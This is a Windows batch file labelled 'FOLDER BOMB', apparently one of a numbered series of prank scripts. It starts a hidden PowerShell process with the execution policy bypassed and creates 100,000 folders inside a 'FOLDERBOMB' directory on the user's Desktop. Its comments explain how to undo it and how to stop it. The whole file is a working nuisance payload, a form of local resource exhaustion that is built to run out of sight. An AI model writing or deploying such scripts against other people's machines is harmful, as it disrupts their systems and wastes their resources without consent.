@echo off
REM ============================================================
REM  2) FOLDER BOMB
REM  Creates 100000 folders inside "FOLDERBOMB" on your Desktop.
REM  Delete the parent folder to undo.
REM  STOP:  taskkill /f /im powershell.exe
REM ============================================================

start "" /b powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "$p=Join-Path ([Environment]::GetFolderPath('Desktop')) 'FOLDERBOMB'; [IO.Directory]::CreateDirectory($p) | Out-Null; for($i=1;$i -le 100000;$i++){ [IO.Directory]::CreateDirectory($p + '\f' + $i) | Out-Null }"

exit